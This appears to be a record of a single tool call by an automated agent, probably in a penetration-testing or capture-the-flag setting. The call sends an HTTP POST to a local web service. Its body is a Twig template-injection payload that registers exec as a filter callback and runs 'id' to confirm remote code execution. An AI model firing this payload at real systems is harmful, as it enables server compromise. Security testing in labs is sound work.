# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response contains uid= confirming exec() works via registerUndefinedFilterCallback","directly_call_identifier":"twig_exec_id_verify","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"}}
```

